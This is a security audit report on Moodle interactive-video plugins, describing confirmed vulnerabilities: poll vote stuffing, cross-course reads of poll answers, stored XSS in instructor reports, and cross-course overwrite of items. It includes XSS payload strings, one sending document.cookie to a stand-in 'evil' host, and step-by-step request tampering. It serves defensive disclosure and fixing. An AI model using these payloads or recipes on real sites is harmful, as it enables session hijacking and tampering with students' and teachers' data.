validate_poll_submission() validates ownership only when `$logid > 0` (:200-211). When `$logid === 0` the sole remaining check is `else if (!$open) { throw 'pollclosed'; }` (:212-214) — there is no query for an existing poll-vote row for this (annotationid, userid). submit_poll.php:121-125 then unconditionally inserts. There is no unique index on the log table covering (cmid, annotationid, userid, char1) — db/install.xml declares only a non-unique (cmid, userid) index — so the database does not backstop it either. The browser always sends `id: submission ? submission.id : 0` (utils.js:589), but nothing forces a caller to.

**How it fails:** Caller: any user who can reach the poll, including a guest on a guest-access course (the client-side guard `if (self.userid <= 1)` at utils.js:569 lives only in JavaScript; the web service accepts userid=1 because its only test is `$params['userid'] != $USER->id`). The attacker scripts the same submit_poll call N times with `id: 0` and their preferred option. Each call inserts a fresh interactivevideo_log row. helper::build_result_summary() (helper.php:224-247) counts records, not distinct voters, and `$total = count($records)` is its denominator, so N calls move an option to an arbitrary share of the result and inflate the vote counter returned at get_results.php:127-131 and rendered to every participant. Chained with the previous finding the attacker does this against a poll in a course they are not in. Secondary effect: an unauthenticated loop against a guest-accessible activity grows interactivevideo_log without bound, and the duplicates then break the mod itself — locallib.php:797-801 does `$DB->get_record('interactivevideo_log', ['annotationid' => ..., 'userid' => ..., 'completionid' => ...])`, which on multiple matches emits 'Found more than one record' and patches whichever row comes first.

**Suggested fix:** On the insert path, look up an existing row for (cmid = $cm->instance, annotationid = $item->id, userid = $USER->id, char1 = 'poll') and either update it or reject; take interactivevideo_util::get_completion_lock($cm->instance, $USER->id) around the check-then-write so two concurrent submits cannot both miss. Add a unique index over that tuple in db/install.xml (mod side) as the backstop. Reject guests explicitly (isguestuser()).

<details><summary>Independent verification</summary>

**Severity:** high stands where guest access (enrol_guest) is enabled on the course, since no real capability beyond guest is then required; on a course without guest access the exploit needs an enrolled user with mod/interactivevideo:view writing only their own rows, which under a strict reading of this rubric ("high = cross-user or cross-course read/write") is medium — integrity/DoS rather than cross-boundary access. Recommend keeping high with that condition stated.

Every element of the claim verified against the code and the guards preceding it.

CONFIRMED — insert path has no duplicate check:
- classes/helper.php:199-214. Ownership is validated only inside the `$logid > 0` branch (:200-211: userid, annotationid and char1 all checked against the loaded row). The `else if (!$open)` branch (:212-214) is the entire validation for an insert; nothing queries the log table for an existing (annotationid, userid) poll row.
- Grepped every DML call in classes/ (excluding privacy): the only log-table reads are helper.php:204 (by id) and submit_poll.php:120 (re-read after update). No dedupe exists anywhere in the plugin, and neither db/install.php nor db/upgrade.php adds a constraint.
- classes/external/submit_poll.php:116-125 inserts unconditionally when id <= 0.

CONFIRMED — no DB backstop:
- mod_interactivevideo db/install.xml:132-134 declares exactly one index on interactivevideo_log: `cmiduserid`, UNIQUE="false", FIELDS="cmid, userid". No unique index covering (cmid, annotationid, userid, char1).

CONFIRMED — the guard is client-side only:
- amd/src is not shipped, but amd/build/utils.min.js.map sourcesContent has the cited lines verbatim: :569 `if (self.userid <= 1) { addNotification(guestcannotvote); return; }` inside the submit click handler, and :589 `id: submission ? submission.id : 0` in the Ajax args. Both are browser-side.

CONFIRMED — guest/low-privilege reachability:
- submit_poll.php:88 `require_login($course, false, $cm)`. The `false` is $autologinguest, which only suppresses auto-login of an anonymous visitor; an already-established guest session is isloggedin() and reaches core's guest-access branch at moodle 5.1 core: lib/moodlelib.php:2604-2616, where try_guestaccess() sets $USER->enrol['tempguest'] and $access = true.
- submit_poll.php:91 requires mod/<modname>:view, and mod_interactivevideo db/access.php:77-87 grants that capability to the `guest` archetype (CAP_ALLOW).
- submit_poll.php:93 is only `$params['userid'] != $USER->id`, so userid=1 is accepted from a guest session.
- Note the same core branch admits any authenticated non-enrolled user on a guest-access course, not just the guest account.

CONFIRMED — impact:
- helper::build_result_summary() classes/helper.php:224-247 sets `$total = count($records)` (:229) and increments per record (:233-243), so N duplicate rows from one actor move an option's percentage arbitrarily.
- get_results.php:127-131 returns count_records over the same unfiltered rows as the participant-visible vote counter.
- Secondary effect at the cited coordinates: mod locallib.php:797-801 is exactly `$DB->get_record('interactivevideo_log', ['annotationid' => $completion->id, 'userid' => $userid, 'completionid' => $record->id])`. The poll rows carry the caller-supplied completionid (submit_poll.php:113) and the JS sends self.completionid, so duplicates share all three keys; moodle_database::get_record_select() then emits the "Found more than one record" debugging notice and patches reset($records).
- Poll closure does bound it: once intg1 has passed, is_poll_open() is false and the insert branch throws pollclosed (helper.php:212-214). Stuffing works for the whole time the poll is open, which is the normal state.

WORDING CORRECTIONS (mechanism unaffected):
1. "unauthenticated loop" overstates it — the guest path needs an established guest session, and the guest-access password where the enrolment instance sets one. Call it "effectively unauthenticated (guest session)".
2. "Chained with the previous finding the attacker does this against a poll in a course they are not in" — that cross-course reach comes entirely from the separate context-derivation defect (submit_poll.php:79-98 derives $cm from the caller's contextid/cmid and then loads the item by annotationid with no check that the item belongs to that cm). This finding on its own is same-course integrity plus unbounded row growth.

</details>

---

### [local_ivpoll] get_results returns every respondent's raw log rows for any poll on the site, keyed on the caller's cmid/annotationid

**Where:** `ivpoll/classes/external/get_results.php:96-121; query keys at 183-191, 242-261`  
**Verification verdict:** CONFIRMED (high confidence)

Same disjunction as submit_poll. `$cm` comes from the supplied contextid (:96-102) and is used for require_login (:105), the capability tests (:108-116), `groups_get_activity_allowed_groups()` (:209) and `$cm->groupingid` (:227) — but every data query is keyed on `$params['cmid']` and `$params['annotationid']` (:189-190, :244-245, :251-252, :258-259) with no check that either belongs to `$cm`. The escalation gate at :110-116 is evaluated against the caller-supplied `$context` too, so the capability and the data come from different objects. When `userid = 0` is passed, fetch_poll_log_records returns whole log rows and they are JSON-encoded straight into the response (:152).

**How it fails:** Caller: anyone holding moodle/grade:viewall in a context they can name — in practice every teacher and non-editing teacher, in their own course. From course A the caller invokes local_ivpoll_get_results with contextid = their own activity's module context, userid = 0, filter = 'all', groupid = 0, and cmid/annotationid set to the instance id and poll item id of a poll in course B (both are small integers; annotationid is enumerable by incrementing until `records`/`summary` stop being empty). require_login and require_capability both evaluate against course A and pass, `moodle/grade:viewall` passes in course A, and the query at :249-253 returns every interactivevideo_log row of course B's poll. The response body carries each row's userid, text1 (the exact options that user chose), timecreated, timemodified, completionid and id. A teacher in one course thereby reads the individual poll answers, and the respondent list, of every course on the site — including polls in courses with restricted enrolment — and gets the row ids needed to drive the update path above.

**Suggested fix:** Derive the module from the item: load the poll item by annotationid, resolve [$cm, $context] from `$item->annotationid`, and run require_login/require_capability against that context. Drop the cmid parameter and use `$cm->instance` in every query. Gate the all-users branch on mod/<modname>:viewreport in that derived context, not on a grade capability in a caller-chosen one.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Confirmed as stated, with the impact understated in one respect. In ivpoll/classes/external/get_results.php, $context and $cm are both derived from the caller-supplied contextid (:96-102), and every guard — require_login (:105), require_capability('mod/<modname>:view') (:108), the escalation gate moodle/grade:viewall || mod/<modname>:grade (:110-116), groups_get_activity_allowed_groups($cm) (:209) and $cm->groupingid (:227) — is evaluated against that object, while every data query is keyed on the independently-supplied $params['cmid'] and $params['annotationid'] (:189-190, :242-246, :249-253, :256-261). Nothing ties the two together; $params['courseid'] is unused. The join in $basesql (:184) constrains only i.type = 'poll', and the default filter path uses no join at all. db/services.php:31-37 declares the function with ajax => true and no capabilities key, so any authenticated user reaches execute(). Correction: the escalation gate at :110 is skipped when userid == $USER->id, so a plain student holding only mod/interactivevideo:view in their own course can call with userid = $USER->id, includeaggregates = true, filter = 'all' and a cross-course cmid/annotationid — :139-142 re-fetches with useridfilter = 0 (the all-users branch at :249-253) and returns the full per-option vote distribution at :147, plus the site-wide vote count at :127-131. The raw per-respondent rows (id, userid, text1, completionid, timecreated, timemodified, json_encoded at :152) still require moodle/grade:viewall or mod/<modname>:grade in a context the caller names, as the finding says.

Verified against the code and every preceding guard. Refutation attempts that failed: (1) no capabilities key or loginrequired override in db/services.php:31-37; (2) $params['cmid'] is never compared to $cm->instance and is not even read on the context_module branch (:98-100); (3) the item-table join at :184 proves only that the annotation is a poll, and the filter='all' path (:249-253) has no join; (4) helper::filter_poll_vote_records (helper.php:71-73) drops only rows whose text1 is not a JSON string array, so full log rows survive to the json_encode at :152; (5) the interactivevideo_log columns cited in the finding all exist (db/install.xml). The only real constraint is that the named context must belong to an interactivevideo/flexbook module so helper::item_table($modname) resolves — any teacher has one. Severity high is right: cross-course read of individual respondents' poll answers for a common teacher capability, plus a cross-course aggregate/count leak available to any user with only :view. Fix: resolve the course module from the item row (annotationid -> items.cmid -> instance) and check the capability against that context, then require that params['cmid'] equal the resolved instance id.

</details>

---

### [local_ivpoll] Stored XSS: learner-controlled reportView is interpolated raw into the teacher's report HTML

**Where:** `ivpoll/amd/build/report_view.min.js.map (embedded source report_view.js):33-55 (sinks at 42-44 inside a single-quoted data-title attribute, and 47 as element content); string built at amd/build/utils.min.js.map (utils.js):617`  
**Verification verdict:** CONFIRMED (high confidence)

renderPollReportView() splits `details.reportView` on '|' (:37) and drops the four segments into a template literal with no escaping — `rdata[0..2]` land inside the single-quoted `data-title` / `data-bs-title` attribute of a tooltip that is explicitly opted into HTML rendering (`data-html="true"`, :41), and `rdata[3]` lands as element content at :47. The value is not server-derived: utils.js:617 builds it in the browser (`details.reportView = ...`) and hands it to `self.toggleCompletion(..., details)`, which posts it to the mod. The mod stores it verbatim — ajax.php:206-207 reads `completiondetails` and `details` as PARAM_RAW and locallib.php:809 writes `$log->text1 = $details` — with no sanitisation anywhere in the round trip. Both entry points into this renderer, main.js:153-155 and fbmain.js:76-78, are the report table.

**How it fails:** Caller: any learner with mod/interactivevideo:view who can complete one poll. Instead of letting the page compute it, they POST directly to the mod's ajax.php with action=save_progress, their own uid, annotationtype=poll and a crafted `details` whose reportView is `##a|b|' onmouseover='fetch("//evil/"+document.cookie)' x='|1` (or any payload that closes the single-quoted attribute at :41-45, since only '|' is treated as a delimiter and nothing filters quotes). The row is stored against their own completion. When a teacher opens the activity's report page, renderPollReportView builds the cell and the payload executes in the teacher's session with the teacher's capabilities — enough to call the mod's own authoring endpoints, or to read the report of every learner. It is stored and fires for every staff member who opens the report.

**Suggested fix:** Escape every interpolated segment before it reaches HTML. utils.js already carries an escapeHtml() (utils.js:35-41) — export it and apply it to rdata[0..3], and additionally escape the single quote (it currently escapes only &, <, > and ") since the sink at :41-45 is a single-quoted attribute. Better still, render the cell from a Mustache template with double-stash placeholders, and have the server rebuild the reportView from the stored vote rather than accepting it from the client.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Stored XSS in local_ivpoll's report cell renderer. renderPollReportView (amd/build/report_view.min.js.map -> src/report_view.js:33-56) splits details.reportView on '|' (:37) and interpolates rdata[0..2] into the single-quoted data-title/data-bs-title attribute of a span that sets data-html="true" (:40, sinks :42-44) and rdata[3] as element content (:47), with no escaping. Reached from main.js:153-155 and fbmain.js:76-78, both of which are the report table renderer. The value is client-composed at utils.js:617 and travels through mod_interactivevideo/type/base.js:1121 -> :1157 as the completiondetails POST field. CORRECTION to the storage citation: it is NOT written to interactivevideo_log.text1 at locallib.php:809 -- that field carries the separate `details` parameter (locallib.php:725/:730). reportView is stored verbatim in interactivevideo_completion.completiondetails at locallib.php:660-663, after ajax.php:206 reads completiondetails as PARAM_RAW and locallib.php:597-616 validates only that the JSON carries a numeric id matching a real gradable item and clamps xp. Nothing sanitises reportView on write or on read: get_report_data* (locallib.php:934/948) selects ac.completiondetails raw and report.js:349-384 parses it and passes `details` to module.renderReportView, whose string DataTables inserts as cell HTML. Authorisation on the write is only mod/interactivevideo:view (ajax.php:197) plus interactivevideo_util::require_user_access (locallib.php:302-308), which returns immediately when the target userid is the caller's own -- so any enrolled learner who has one poll interaction available can POST action=save_progress with a crafted completiondetails whose reportView is e.g. `##a|b|' onmouseover='<js>' x='|1`, breaking out of the single-quoted data-title at :44 and adding an event handler to the span, or using an <img onerror> in the rdata[3] content sink at :47. The payload then executes in the session of every teacher who opens the activity report page (mod/interactivevideo:viewreport), with that teacher's authoring capabilities.

**Severity:** Keep high. The rubric's medium tier mentions "stored XSS reachable by a low-privilege user", but here a learner with only mod/interactivevideo:view stores the payload and it executes in a teacher's session on the report page, which is a student-to-teacher privilege escalation with the mod's authoring endpoints reachable from that session. Not critical: it needs an enrolled account and a poll interaction in the activity, and it fires only when staff open the report.

Refutation attempts and what they found: (1) Server-side validation of completiondetails exists but only covers `id` and `xp` (locallib.php:598-616) -- reportView passes through untouched. (2) require_user_access does not block self-writes (locallib.php:304-306, early return for own userid), so no elevated capability is needed. (3) The BS4->BS5 rewrite at report.js:366-371 operates on the stored string before rendering and is not a sanitiser. (4) No format_text/clean_param/s() anywhere on the completiondetails read path. (5) Both cited entry points (main.js:153-155, fbmain.js:76-78) verified verbatim. Two accuracy notes that do not refute the finding: the sample payload's document.cookie exfiltration is inert because Moodle's session cookie is HttpOnly -- the real impact is arbitrary JS in the teacher's authenticated session; and data-html="true" sits at :40, not :41. IMPORTANT SCOPE FINDING: mod_interactivevideo's own amd/src/type/base.js:1668-1687 has the identical unescaped reportView interpolation (rdata[0]/[1] into a single-quoted title attribute at :1678-1679, rdata[2] as content at :1680), so this is an inherited defect class shared by the base renderer and every content type overriding it. A fix confined to local_ivpoll would leave the base path and the other content types exposed; the escaping belongs in the mod's base renderer and in each override, or the value should be built server-side rather than accepted from the client.

</details>

---

### [local_ivpoll] The poll edit forms inherit base_form's caller-supplied-context authority and update items by a payload id

**Where:** `ivpoll/classes/form.php:50-59, 61-72 (and the identical shape in classes/fbform.php:56-63, 65-76)`  
**Verification verdict:** CONFIRMED (high confidence)

form.php extends \mod_interactivevideo\form\base_form, whose get_context_for_dynamic_submission() returns `\context::instance_by_id($this->optional_param('contextid', ...))` and whose check_access_for_dynamic_submission() requires mod/interactivevideo:addinstance on that caller-supplied context (mod base_form.php:36-45). process_dynamic_submission() then writes with ids that come from the same payload: `update_record('interactivevideo_items', $fromform)` keyed on `$fromform->id` (:53) or an insert carrying `$fromform->cmid`, `annotationid` and `courseid` (:58, populated from optional_param at base_form.php:67-69), and file_save_draft_area_files() against `$fromform->contextid` (:61-72). On the submit leg core does not resend the JS args, so every one of those values is an editable hidden input. The item id is never checked against the authorising context. fbform.php repeats it for flexbook_items.

**How it fails:** Caller: anyone holding mod/interactivevideo:addinstance in any single course — an ordinary teacher. They open the poll add/edit form in their own course B, and on submit edit the hidden inputs to keep contextid = course B's module context (which is what the capability is checked against) while setting id = the id of any interactivevideo_items row on the site. update_record at :53 overwrites that foreign interaction wholesale — its title, content, timestamp, options, completion tracking and xp — in a course they have no role in. With id = 0 they instead insert a new interaction into another activity by setting cmid/annotationid/courseid to that activity's values, and the draft files are saved into whichever contextid they named. Either way the write lands outside the context that authorised it.

**Suggested fix:** This is the base_form defect the mod tracks as open item 1; it has to be fixed in the parent, and these two subclasses verified against it. get_context_for_dynamic_submission() must derive the context from the object — for an edit, from the item's own annotationid via interactivevideo_util::resolve_instance_context(); for an add, from the supplied cmid validated as an interactive video the caller may edit. process_dynamic_submission() must then force contextid, cmid, annotationid and courseid from that resolved module, and refuse an id whose row does not belong to it. Require mod/interactivevideo:edit rather than :addinstance for an edit.

<details><summary>Independent verification</summary>

**Correction from the verifier:** local_ivpoll's edit forms let any user holding mod/interactivevideo:addinstance in one course overwrite or create interactivevideo_items rows anywhere on the site. classes/form.php:26 extends \mod_interactivevideo\form\base_form, whose get_context_for_dynamic_submission() (mod classes/form/base_form.php:35-38) returns \context::instance_by_id() of a caller-supplied contextid and whose check_access_for_dynamic_submission() (:43-45) requires mod/interactivevideo:addinstance on that same caller-supplied context. standard_elements() (:212-228) emits contextid, id, courseid, cmid and annotationid as plain hidden inputs, and MoodleQuickForm::optional_param() (lib/formslib.php:1822) plus moodleform::optional_param() (:580) read _ajaxformdata first, so all five arrive from the caller's payload on the submit leg. local_ivpoll\form::process_dynamic_submission() then writes with them: update_record('interactivevideo_items', $fromform) keyed on the payload id (classes/form.php:53), insert at :58, and file_save_draft_area_files() at :61-72. The item id is never checked against the authorising context.

Two detail corrections that do not change the mechanism. (1) classes/fbform.php:26 extends \mod_flexbook\form\base_form, not the interactivevideo one; that class carries the byte-identical defect (caller-supplied contextid, require_capability('mod/flexbook:addinstance') on it), so the same write against flexbook_items at fbform.php:56-63 and 65-76 is real, but it is gated on mod/flexbook:addinstance and only exists where mod_flexbook is installed. (2) The draft-file save at form.php:61-72 targets $fromform->contextid, which is the same context that authorised the call, so it is not an independent save-anywhere primitive; its consequence is that when id names a foreign item, the victim's item content is rewritten to reference files living in the attacker's context.

Root cause is inherited from mod_interactivevideo's base_form, already tracked as open finding #1 in the mod's CLAUDE.md. local_ivpoll is a distinct location because it overrides process_dynamic_submission() and performs the write itself without adding any object-derived check; fixing base_form alone will not close it unless the derived context also constrains the id these overrides write.

**Severity:** Keep high, with a caveat. By the literal rubric this sits between medium ("requires a real capability but is scoped wrongly") and high, since it needs mod/interactivevideo:addinstance rather than a :view-level capability. High is the right call because the scoping error grants site-wide cross-course destructive write to every editing teacher on the site, and because the fleet already rates the identical shape in mod base_form as high (CLAUDE.md open finding #1). The fbform.php half is high only on sites running mod_flexbook.

Verified against mod_interactivevideo main at commit 3a6507a and Moodle 5.2 core at moodle 5.2 core.

Guards read and found not to block the path:
- core_form\external\dynamic_form::execute() (public/lib/form/classes/external/dynamic_form.php:53-95) admits any class passing is_subclass_of(\core_form\dynamic_form::class) and adds no scoping of its own; the form class name 'local_ivpoll\form' is published in local_ivpoll\main::get_property() ('form' key), and 'local_ivpoll\fbform' as 'fbform', so both are directly reachable by name.
- core_form\dynamic_form::__construct() (public/lib/form/classes/dynamic_form.php:51-73) is final and runs exactly two checks when $isajaxsubmission is true: external_api::validate_context($this->get_context_for_dynamic_submission()) at :68 and $this->check_access_for_dynamic_submission() at :70. Both consume the same caller-supplied contextid. Nothing else validates.
- No override of get_context_for_dynamic_submission() or check_access_for_dynamic_submission() exists in local_ivpoll\form or local_ivpoll\fbform; both inherit the base implementations. set_data_for_dynamic_submission() in form.php:31-35 builds data purely from optional_param via set_data_default(), so the form-load leg leaks nothing from the DB — the impact is write, not read.
- $DB->update_record() filters the object against the table's real columns, and interactivevideo_items declares courseid, cmid, annotationid and contextid (db/install.xml:40-42, :63), so every attacker-supplied hidden field survives the filter and lands in the row.
- mod/interactivevideo:addinstance is contextlevel CONTEXT_COURSE with archetypes manager and editingteacher (db/access.php:31-40), confirming the "ordinary teacher in any single course" caller.

Concrete path: an editing teacher in course B opens the poll editor, and on submit keeps contextid = course B's module context (which is what is authorised) while setting id to any interactivevideo_items row id on the site. form.php:53 overwrites that foreign row's title, content, timestamp, text1 poll options, completiontracking and xp — and, because courseid/cmid/annotationid are also in the payload, can relocate the row into their own activity. With id = 0 they instead insert a new interaction into another activity by naming its cmid/annotationid/courseid. Errors surface as HTTP 200 error bodies per the mod's AJAX_SCRIPT behaviour, so probing is quiet.

Suggested fix shape, matching what the four already-fixed dynamic forms do: derive the context from the object — for id > 0 load the interactivevideo_items row, resolve its module via interactivevideo_util::resolve_instance_context() on the row's annotationid, and check the capability against that; for id = 0 resolve from the submitted annotationid and force courseid/cmid/annotationid/contextid to the resolved module's values rather than trusting the payload. Because base_form is the class fourteen local_iv* content types extend, the fix belongs in base_form with the ivpoll overrides delegating to it, and must not change any public method signature (see the dependants trap in the mod's CLAUDE.md).

</details>

---

### [local_ivquestion] Stored XSS in the instructor report: learner-controlled completiondetails.reportView is interpolated raw into HTML

**Where:** `ivquestion/amd/src/main.js (recovered from amd/build/main.min.js.map):main.js:70-95 (sinks at :81-84, :85, :86); identical duplicate in fbmain.js:94-119 (sinks at :105-108, :109, :110); string constructed at utils.js:157-162`  
**Verification verdict:** CONFIRMED (high confidence)

renderReportView() splits details.reportView on '|' and interpolates the six parts into a template literal with no escaping: rdata[0..3] land inside a single-quoted data-bs-title='...' attribute that is paired with data-bs-html="true" (so Bootstrap renders it as HTML), rdata[4] lands inside class="...", and rdata[5] lands directly as element content in <span>${rdata[5].trim()}</span>. details.reportView is a string the learner's own browser builds (utils.js:157-162) and POSTs to the server; the server never sanitises it. mod ajax.php:206 reads completiondetails as PARAM_RAW, and interactivevideo_util::save_progress() (locallib.php:597-616) validates only that completion->id is numeric and is a real gradable item, and clamps completion->xp — reportView is stored verbatim. The only server-side touch anywhere is clean_param($reportview, PARAM_RAW) at locallib.php:2172, which is a no-op for HTML. The plugin's override is strictly worse than mod type/base.js:1668's default, which exposes only three parts and none as bare element content.

**How it fails:** Actor: any enrolled student holding only mod/interactivevideo:view on a course containing an interactive video with a local_ivquestion interaction that has completion tracking enabled. The student POSTs to /mod/interactivevideo/ajax.php with action=save_progress, their own sesskey, id=<interactivevideo instance id>, uid=<their own userid> (require_user_access returns immediately for the caller's own record), the other required params, and completiondetails={"id":<the question item id>,"hasDetails":true,"xp":0,"percent":0,"reportView":"##x|x|x|x|x|<img src=x onerror=fetch('https://evil/'+document.cookie)>"}. save_progress accepts it (id is a real gradable item, xp is within range) and stores the row. Later a teacher opens report.php for that activity; report.js:378 dispatches the cell to local_ivquestion/main.renderReportView, and rdata[5] is injected into the grid as live HTML, executing in the teacher's session. From there the payload can drive any endpoint the teacher can reach (quick_edit_field, delete_completion_data, override XP) as the teacher. Two further sinks in the same string need no '<': rdata[4] escapes the class attribute with a double quote, and rdata[0..3] escape the single-quoted data-bs-title, which Bootstrap then renders as HTML because data-bs-html="true".

**Suggested fix:** Escape every interpolated part before it reaches HTML. Build the cell with document.createElement + textContent, or run each rdata[n] through an escaper that also handles quotes (the mod's own escapeHtml-with-quotes idiom from the content-types modal fix), and drop data-bs-html="true" so the tooltip title is treated as text. rdata[4] is a CSS class name and must be validated against a fixed allowlist ('fa fa-check text-success' / 'fa fa-xmark text-danger'), not interpolated. Apply the same change to fbmain.js:94-119. Server-side, save_progress should also constrain reportView (length cap plus a strip of '<' and quotes) so a stored payload cannot survive a future renderer that forgets to escape.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Stored XSS in the instructor report: local_ivquestion's renderReportView interpolates the learner-controlled completiondetails.reportView into HTML with no escaping. Confirmed at ivquestion/amd/src/main.js:70-95 (recovered from amd/build/main.min.js.map; the repo ships no amd/src) with sinks at :81-84 (inside the single-quoted data-bs-title attribute, paired with data-bs-html="true" at :78, so Bootstrap renders the value as HTML), :85 (class="${rdata[4].trim()}") and :86 (<span>${rdata[5].trim()}</span>, bare element content); byte-identical duplicate in fbmain.js:94-119 with sinks at :105-108, :109, :110. The string is built in the learner's browser at utils.js:157-162 and POSTed via self.toggleCompletion() at utils.js:168.

Three supporting details in the original are wrong and are corrected here:

1. save_progress is at locallib.php:628, not :597-616; its validation block is :675-694. The substance holds: it validates only that completion->id is numeric and is a real gradable item of this activity (:676-687) and clamps completion->xp (:691-694). reportView is never inspected and is stored verbatim at :741.

2. The only clean_param on a reportView is at locallib.php:2278, not :2172 (that line is a delete_area_files call), and it sits inside override_completion_xp() — an instructor-only XP-override path — rather than being a general server-side touch. It is PARAM_RAW, so a no-op either way; the conclusion is unaffected.

3. The claim that the mod's default renderer "exposes only three parts and none as bare element content" is false. type/base.js:1678 renders <span>${rdata[2]?.trim()}</span> — bare element content — and :1675-1677 interpolates rdata[0..1] into a single-quoted title='...' attribute carrying data-html="true". The default has the same defect class with a smaller surface (three parts, no class-attribute sink). local_ivquestion's override is worse in surface, not different in kind, and the root defect is inherited from mod_interactivevideo, so the same payload also fires through the default renderer for any content type that does not override it.

The exploitation path is confirmed unchanged. ajax.php:193-199 derives the module context from the instance and requires only mod/interactivevideo:view, then calls require_user_access($userid, $modulecontext, 'mod/interactivevideo:editreport'), which returns immediately for the caller's own record — so any enrolled student can POST action=save_progress with their own sesskey and uid and an arbitrary completiondetails.reportView, provided completion->id names a real gradable interaction (local_ivquestion declares hascompletion => true at classes/main.php:49). Delivery to the teacher is intact end to end: classes/main.php:43 name => 'question' and :46 amdmodule => 'local_ivquestion/main'; templates/reporttable.mustache:130 emits data-type="{{type}}"; report.js:373 resolves relContentTypeAmd[ctype] and :378 dispatches to the plugin's renderReportView, whose return value DataTables inserts as cell HTML. report.js:366-371 only rewrites BS4 attribute names to BS5 and performs no sanitisation.

**Severity:** none — high is correct. Stored XSS written by a user holding only mod/interactivevideo:view, executing in the session of a teacher holding :viewreport/:editreport, i.e. cross-user and a privilege escalation into an authoring role.

Verified by extracting sourcesContent from amd/build/*.min.js.map (the plugin ships no amd/src) and reading every guard on the write and read paths in the mod at interactivevideo (worktree branch claude/plugin-race-conditions-performance-84eb10).

What I tried in order to refute it, and what each attempt found:

- Whether a capability gate blocks the write. ajax.php:193-199: resolve_instance_context, require_login, require_capability('mod/interactivevideo:view'), then require_user_access(..., 'mod/interactivevideo:editreport'). The third argument is the capability needed to write ANOTHER user's record; for the caller's own uid the helper returns before checking it. A plain enrolled student passes.
- Whether the server sanitises reportView. It does not. save_progress decodes the JSON, validates id against get_completion_items(), clamps xp, re-encodes and stores. The re-encode at :693 preserves reportView byte for byte, and the branch is only taken when xp is set — either way the value survives to :741.
- Whether the mod strips HTML on read. report.js:366-371 does five regex replaces of BS4 attribute names to BS5 equivalents. None of them removes a tag, a quote or an angle bracket.
- Whether the plugin's renderer is actually reached for a question item. Yes: name 'question' keys relContentTypeAmd, the report table th carries data-type="{{type}}", and report.js:373-378 looks the module up by that value and calls renderReportView. The else branch at :385-387 is only for a missing module.
- Whether DataTables escapes the render() return. It does not; the string is inserted as cell HTML, which is the premise the mod's own default renderer relies on to emit its markup at all.
- Whether the three sinks are real. The data-bs-title sink is delimited by single quotes and the element sets data-bs-html="true" on the line above, so a bare apostrophe breaks the attribute and Bootstrap then parses the injected markup as HTML. The class sink is delimited by double quotes. The rdata[5] sink needs only a literal '<'. None of the three requires a character that any layer removes.

The only place the original overstates is the comparison to the mod's default, which carries the same defect at type/base.js:1675-1678. That makes the finding broader than written rather than narrower: fixing local_ivquestion alone leaves the identical primitive open through the mod's default renderer for every content type without an override, so the fix belongs in both places. Escaping all six parts before interpolation is the minimum; the class part should additionally be constrained to an allowlist, since it is a style token and never needs arbitrary text.

</details>

---

### [local_ivquestion] Form override writes interactivevideo_items by a caller-supplied id after checking the capability on a caller-supplied contextid

**Where:** `ivquestion/classes/form.php:form.php:53-88 (update at :68, insert at :72, file_save_draft_area_files at :76-84, second update at :85); authority established in mod classes/form/base_form.php:35-45; same shape against flexbook_items at fbform.php:53-90 (:67, :71, :84)`  
**Verification verdict:** CONFIRMED (high confidence)

The inherited check_access_for_dynamic_submission() (mod base_form.php:43-45) does require_capability('mod/interactivevideo:addinstance', context::instance_by_id($this->optional_param('contextid'))) — the context is whatever the caller names. process_dynamic_submission() then writes a row identified by a DIFFERENT caller-supplied value: $fromform->id, which arrives as the hidden 'id' element registered at base_form.php:218-219. Nothing re-derives the course module from the row being written, and nothing asserts that the target row's annotationid/contextid belong to the context that authorised the call. $fromform also carries caller-supplied contextid, courseid, cmid, annotationid and type (base_form.php:212-228), so update_record overwrites all of them. This is the defect class the mod's CLAUDE.md tracks as open item 1 against base_form — but because this plugin OVERRIDES process_dynamic_submission, fixing base_form alone will not fix it here, and the override adds a second sink (file_save_draft_area_files into the caller-named $fromform->contextid at :77).

**How it fails:** Actor: any user with mod/interactivevideo:addinstance in one course — the default editingteacher archetype, so a teacher in course A with no relationship to course B. They open the question editor in their own activity in course A. On the submit leg core does not resend the JS args: every value is a hidden input in the posted form. They keep contextid = their own module context in A (so the capability check passes) and change hidden id to an interactivevideo_items.id belonging to an activity in course B, obtainable by incrementing. form.php:68 then runs update_record('interactivevideo_items', $fromform) against that foreign row, overwriting its content, title, xp, completiontracking, type, timestamp — and its annotationid, courseid, cmid and contextid, so the row can be re-pointed at a third activity or orphaned outright. Setting type re-points the row at another content type's renderer. Because the row's contextid is what main.php:82-87 later feeds to file_rewrite_pluginfile_urls, and what form.php:77 feeds to file_save_draft_area_files, the attacker also chooses which context the interaction's embedded files are written to and served from. Net effect: cross-course destruction and silent rewriting of another course's assessment content by a teacher who has no access to that course. The same POST against the flexbook form (fbform.php:67) does the same to flexbook_items.

**Suggested fix:** Derive authority from the object. When id > 0, load the interactivevideo_items row first, resolve its course module with interactivevideo_util::resolve_instance_context($row->annotationid), and require mod/interactivevideo:edit against THAT module context; then force contextid, courseid, cmid and annotationid onto the payload from the resolved cm rather than accepting the posted values. When id == 0, the posted contextid may authorise the insert, but annotationid/courseid/cmid must still be derived from the cm that context belongs to. Mirror what the mod already did for quicksettings_form/reset_form via resolve_cm_context(), and cover it with the pattern in mod tests/dynamic_form_context_test.php. Apply the identical change to fbform.php. Note the mod's public-API constraint: do not change any \interactivevideo_util public signature while doing this.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Same claim, with two impact details corrected. (1) The file sink at form.php:76-84 is NOT an additional cross-context file-write primitive: file_save_draft_area_files writes into $fromform->contextid, which is the same submitted value get_context_for_dynamic_submission() reads, so it must equal the context where the capability passed or the call is rejected. What is real is the consequence of the column overwrite — the victim row's contextid is repointed at the attacker's context, and main.php:82-87 feeds the row's own contextid to file_rewrite_pluginfile_urls, so course B thereafter renders that interaction's embedded files out of the attacker's context. (2) "Fixing base_form alone will not fix it here" holds only if the base_form fix lands in process_dynamic_submission. form.php overrides process_dynamic_submission but NOT get_context_for_dynamic_submission or check_access_for_dynamic_submission, so a fix that derives the authorising context from the row named by 'id' — the correct fix — does cover this subclass and all fourteen others. The override still matters, because it is a second write site that any process-level hardening would miss, and because it must be re-verified after the base_form change.

**Severity:** Keep high. The rubric's "medium" tier (real capability, scoped wrongly) undersells it: the capability is held in course A and the write lands in course B, which is the cross-course-write case the "high" tier describes. It is also consistent with the mod's own CLAUDE.md, which already rates the identical shape in base_form.php:34-44 as high. Not critical: it needs an editing capability somewhere, not merely any authenticated account.

CONFIRMED at every cited line.

